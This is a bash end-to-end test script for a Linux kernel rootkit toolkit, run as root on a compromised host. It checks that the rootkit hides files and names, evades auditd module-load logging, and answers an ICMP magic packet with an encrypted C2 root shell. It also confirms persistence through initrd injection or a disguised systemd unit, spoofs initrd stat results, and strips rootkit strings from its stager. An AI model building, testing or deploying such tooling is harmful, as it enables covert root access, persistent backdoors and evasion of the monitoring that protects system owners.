#!/bin/bash
# e2e_test.sh — E2E validation of the full toolkit chain
# Run on the TARGET host as root after deploy.
# Exit 0 = all pass, nonzero = failure.
#
# Checks:
#   1. Module armed (pattern hiding active)
#   2. No kernel oops
#   3. No auditd finit_module events
#   4. ICMP trigger → PTY root shell (id -u = 0)
#   5. No plaintext .ko on disk
#   6. Stager has zero rootkit strings

set -u
PASS=0; FAIL=0
RED='\033[0;31m'; GREEN='\033[0;32m'; NC='\033[0m'

ok()   { echo -e "  ${GREEN}✓${NC} $1"; PASS=$((PASS+1)); }
bad()  { echo -e "  ${RED}✗${NC} $1"; FAIL=$((FAIL+1)); }

echo "=== E2E TEST SUITE ==="
echo ""

# ---- 1. Module armed (pattern hiding) ----
echo "1. Module armed (pattern hiding):"
# Round 26: the unlink deny leaves a stale hidden fixture in place after a
# run (a plain rm gets ENOENT), so the fixture name must be per-run unique
# or the next run's touch would be write-denied on the existing name.
_e2e_fix="/tmp/jira_e2etest_$$$(date +%s%N 2>/dev/null || date +%s)"
touch "$_e2e_fix"
if ! ls /tmp/ | grep -q "jira_e2etest_"; then
    ok "jira pattern hidden"
else
    bad "jira pattern VISIBLE (module not armed)"
fi
rm -f "$_e2e_fix"

# ---- 2. Kernel oops ----
echo "2. Kernel oops:"
OOPS=$(dmesg 2>/dev/null | grep -cE "Oops|BUG: " || true)
if [ "$OOPS" = "0" ]; then
    ok "no kernel oops"
else
    bad "kernel oops found ($OOPS)"
fi

# ---- 3. Auditd finit_module (this boot only) ----
# Whole-log grep is wrong: one historical manual insmod fails it forever.
# Scope to events since boot; loading happens from the initrd chain, i.e.
# before auditd exists.
echo "3. Auditd module-load events (since boot):"
_AUDITCTL=$(command -v auditctl 2>/dev/null || true)
[ -n "$_AUDITCTL" ] || { [ -x /usr/sbin/auditctl ] && _AUDITCTL=/usr/sbin/auditctl; }
[ -n "$_AUDITCTL" ] || { [ -x /sbin/auditctl ] && _AUDITCTL=/sbin/auditctl; }
if [ -z "$_AUDITCTL" ]; then
    bad "auditctl absent — kmod_load audit check not exercised"
elif ! "$_AUDITCTL" -l 2>/dev/null | grep -q 'kmod_load'; then
    bad "audit rule kmod_load not installed — finit_module check would be vacuous"
elif command -v ausearch >/dev/null 2>&1 && [ -f /var/log/audit/audit.log ]; then
    AUD=$(ausearch -ts boot -k kmod_load 2>/dev/null | grep -c "finit_module" || true)
    [ -z "$AUD" ] && AUD=0
    if [ "$AUD" = "0" ]; then
        ok "no finit_module since boot (kmod_load rule active)"
    else
        bad "finit_module events since boot ($AUD)"
    fi
else
    bad "ausearch/audit.log absent — finit_module audit check not exercised"
fi

# ---- 4. ICMP trigger → PTY root shell ----
echo "4. ICMP trigger → PTY root shell:"
# The loader speaks the ChaCha20-framed relay, so a plaintext listener would
# only ever see ciphertext. server/c2_session.py is the matching peer (same
# code the battery C8 check uses); it is started further below.

# v6: loader is EMBEDDED in the module (memfd exec) — assert NO loader
# file exists on the rootfs.
if [ -f /var/lib/.system_kd ]; then
    bad "loader file exists at /var/lib/.system_kd (should be embedded)"
else
    ok "no loader file on rootfs (embedded in module)"
fi

# NOTE: the embedded loader targets the production C2 port from the
# module build (config.mk C2_PORT). Use the SAME port here; the module
# blocks new binds on the hidden port.
SCRIPT_DIR="$(cd "$(dirname "$0")/.." && pwd)"
C2SRV="$SCRIPT_DIR/server/c2_session.py"
# The release layout stages the peer at dist/c2_session.py (same fallback
# the battery uses); a dev bundle may also keep it at scripts/.
[ -f "$C2SRV" ] || C2SRV="$SCRIPT_DIR/dist/c2_session.py"

# the secret/seq/port are per-build in config.mk — feed them to the trigger
if [ -f "$SCRIPT_DIR/config.mk" ]; then
    TRIGGER_SECRET=$(awk '$1=="TRIGGER_SECRET"{print $3}' "$SCRIPT_DIR/config.mk")
    ICMP_MAGIC_SEQ=$(awk '$1=="ICMP_MAGIC_SEQ"{print $3}' "$SCRIPT_DIR/config.mk")
    C2_PORT=$(awk '$1=="C2_PORT"{print $3}' "$SCRIPT_DIR/config.mk")
fi
C2_PORT=${C2_PORT:-8443}
C2_IP_CFG=$(awk '$1=="C2_IP"{print $3}' "$SCRIPT_DIR/config.mk" 2>/dev/null | head -1)
export TRIGGER_SECRET ICMP_MAGIC_SEQ

if [ -n "$C2_IP_CFG" ] && [ "$C2_IP_CFG" != "127.0.0.1" ] && [ "$C2_IP_CFG" != "localhost" ]; then
    bad "C2_IP=$C2_IP_CFG is remote — relay check not exercised (rebuild with C2_IP=127.0.0.1)"
elif [ ! -f "$C2SRV" ]; then
    bad "server/c2_session.py missing — cannot speak the encrypted relay"
else
    nohup env TRIGGER_SECRET="$TRIGGER_SECRET" python3 -u "$C2SRV" --listen "$C2_PORT" \
        --auto-cmd 'id -u' > /tmp/e2e_result.txt 2>/tmp/e2e_c2.err &
    LPID=$!
    sleep 1
    python3 "$SCRIPT_DIR/scripts/trigger.py" 127.0.0.1 >/dev/null 2>&1
    sleep 30
    kill $LPID 2>/dev/null
    if tr -d '\r' < /tmp/e2e_result.txt | grep -qx '0'; then
        ok "ICMP → PTY root shell (id -u = 0, encrypted relay)"
    else
        bad "ICMP trigger failed: $(head -c 200 /tmp/e2e_result.txt 2>/dev/null | tr '\n' ' ')"
    fi
    rm -f /tmp/e2e_c2.err
fi
rm -f /tmp/e2e_result.txt

# ---- 5. No plaintext .ko on disk ----
echo "5. Plaintext .ko on disk:"
KO_COUNT=$(ls /lib/modules/$(uname -r)/kernel/extra/ 2>/dev/null | wc -l)
if [ "$KO_COUNT" = "0" ]; then
    ok "no .ko in kernel/extra"
else
    bad "plaintext .ko found in kernel/extra ($KO_COUNT files)"
fi

# ---- 6. Persistence footprint (kernel-level: initrd) ----
echo "6. Persistence footprint:"
CRON_HITS=$(crontab -l 2>/dev/null | grep -ciE "SYS_CACHE|system-cache-update" || true)
CRON_HITS=${CRON_HITS:-0}
if [ "$CRON_HITS" = "0" ]; then
    ok "no cron persistence lines"
else
    bad "cron persistence found ($CRON_HITS lines)"
fi
if [ -f /var/lib/.system_kd ]; then
    bad "loader file exists at /var/lib/.system_kd (v6: must be embedded)"
else
    ok "no loader file on rootfs"
fi
INITRD="/boot/initrd.img-$(uname -r)"
[ -f "$INITRD" ] || INITRD="/boot/initramfs-$(uname -r).img"
# 4.1-4.16 (Ubuntu 4.4.x) cannot load from the initrd: kprobes on the stat
# wrappers fire during SSH auth and lock the box out before sshd. install.sh
# uses a systemd oneshot + /var/lib/.cache_sys there instead, so the initrd
# payload assertion does not apply — assert that deployment shape.
SVC_FILE=/etc/systemd/system/kmod-net-mgr.service
PAYLOAD_DIR=/var/lib/.cache_sys
# The armed module hides these names (that is the point), so the assertion
# runs inside the operator unlock window the way install/uninstall do.
_unlock=0
if [ -n "${TRIGGER_SECRET:-}" ] && [ -f "$SCRIPT_DIR/scripts/unlock.py" ]; then
    if python3 "$SCRIPT_DIR/scripts/unlock.py" --write >/dev/null 2>&1; then
        _unlock=1
        # The module re-reads the token from its workqueue, so the window
        # opens a moment after the write — poll instead of racing it.
        for _ in 1 2 3 4 5 6 7 8; do
            [ -f "$SVC_FILE" ] || [ -d "$PAYLOAD_DIR" ] && break
            sleep 1
        done
    fi
fi
# The systemd shape exists only on 4.1-4.16 (install.sh USE_SYSTEMD): there
# the unit file is the anchor. On newer kernels PAYLOAD_DIR is also present
# (the initrd injector stages there) but persistence is the initrd, so keying
# this branch on PAYLOAD_DIR alone failed them.
if [ -f "$SVC_FILE" ]; then
    _s_ok=1
    systemctl is-enabled --quiet kmod-net-mgr.service 2>/dev/null || _s_ok=0
    [ -f "$PAYLOAD_DIR/blob.bin" ] && [ -f "$PAYLOAD_DIR/stager" ] || _s_ok=0
    [ "$(stat -c %a "$PAYLOAD_DIR/stager" 2>/dev/null)" = "700" ] || _s_ok=0
    [ "$(stat -c %a "$PAYLOAD_DIR/blob.bin" 2>/dev/null)" = "600" ] || _s_ok=0
    if [ "$_s_ok" = "1" ]; then
        ok "systemd persistence active (unit enabled, payload 0700/0600)"
    else
        bad "systemd persistence incomplete (unit enabled? payload files/modes)"
    fi
    INITRD=""
fi
[ "$_unlock" = "1" ] && python3 "$SCRIPT_DIR/scripts/unlock.py" --remove >/dev/null 2>&1
# v6.3x: no on-disk backup any more — assert the payload is IN the initrd.
# lsinitramfs enumerates via getdents, which the ARMED module filters: a
# .cache_* member is hidden from that listing even though it is present in
# the archive. Parse the raw file instead (read-side filtering only touches
# known proc secrets, not the cpio payload), so this works armed and unarmed.
if [ -n "$INITRD" ]; then
_pay_ok=0
python3 - "$INITRD" "$SCRIPT_DIR/persist" <<'PYPAY' 2>/dev/null && _pay_ok=1
import sys, subprocess
path, pdir = sys.argv[1], sys.argv[2]
sys.path.insert(0, pdir)
from initrd_inject import split_initrd, DEC
from cpio_edit import parse_archives, clean_name
d = open(path, 'rb').read()
parts = split_initrd(d)
if not parts:
    sys.exit(1)
_e, m, k = parts
if k != 'cpio':
    m = subprocess.run(DEC[k], input=m, stdout=subprocess.PIPE, stderr=subprocess.PIPE).stdout
names = {clean_name(n) for ar in parse_archives(_e + m)[0]
         for n, _ in ar['entries']}
sys.exit(0 if any('cache_sysdata' in n for n in names) else 1)
PYPAY
if [ "$_pay_ok" = "1" ]; then
    ok "initrd persistence active (payload inside initrd, raw-parse)"
elif lsinitramfs "$INITRD" 2>/dev/null | grep -q "cache_sysdata"; then
    ok "initrd persistence active (payload inside initrd, lsinitramfs)"
else
    bad "payload missing from initrd (persistence not deployed?)"
fi
# Strict stale-boot guard: a forced reboot without an XFS journal checkpoint
# can leave GRUB reading the pre-rewrite initrd while the mounted root (after
# journal replay) shows the new payload on disk. Compare the kernel's booted
# initrd size with the real on-disk size (open+seek, not stat: the armed
# module spoofs initrd stat back to the pre-inject baseline).
_boot_kb=$(dmesg 2>/dev/null | awk '/Freeing initrd memory:/{for(i=1;i<=NF;i++){if($i ~ /^[0-9]+[kK]$/){gsub(/[kK]/,"",$i); v=$i}}} END{print v}')
_disk_sz=$(python3 -c 'import sys;f=open(sys.argv[1],"rb");print(f.seek(0,2))' "$INITRD" 2>/dev/null || echo 0)
_want_kb=$(( (_disk_sz + 4095) / 4096 * 4 ))
if [ -n "$_boot_kb" ] && [ "$_boot_kb" -ge $((_want_kb - 4)) ] && [ "$_boot_kb" -le $((_want_kb + 4)) ]; then
    ok "booted initrd matches on-disk image (${_boot_kb}k)"
else
    bad "booted initrd is stale: dmesg ${_boot_kb:-missing}k vs disk ${_want_kb}k"
fi
fi

# ---- 7. Stager fingerprint ----
echo "7. Stager fingerprint:"
STAGER_CFG=$(awk '$1=="STAGER_PATH"{print $3}' "$SCRIPT_DIR/config.mk" 2>/dev/null || true)
STAGER_BIN="${STAGER_PATH:-${STAGER_CFG:-/var/lib/.config_helper}}"
if [ ! -f "$STAGER_BIN" ] && [ -f "$SCRIPT_DIR/dist/stager" ]; then
    STAGER_BIN="$SCRIPT_DIR/dist/stager"
fi
if [ -f "$STAGER_BIN" ]; then
    HITS=$(strings "$STAGER_BIN" 2>/dev/null | grep -ciE "singularity|rootkit|net_core_helper|finit_module|memfd" || true)
    [ -z "$HITS" ] && HITS=0
    if [ "$HITS" = "0" ]; then
        ok "stager has zero rootkit strings"
    else
        bad "stager has $HITS rootkit strings"
    fi
else
    bad "stager binary not found — fingerprint check not exercised"
fi

# ---- Summary ----
echo ""
echo "=== RESULTS: $PASS pass, $FAIL fail ==="
if [ $FAIL -eq 0 ]; then
    echo "ALL PASS"
    exit 0
else
    echo "FAILURES DETECTED"
    exit 1
fi
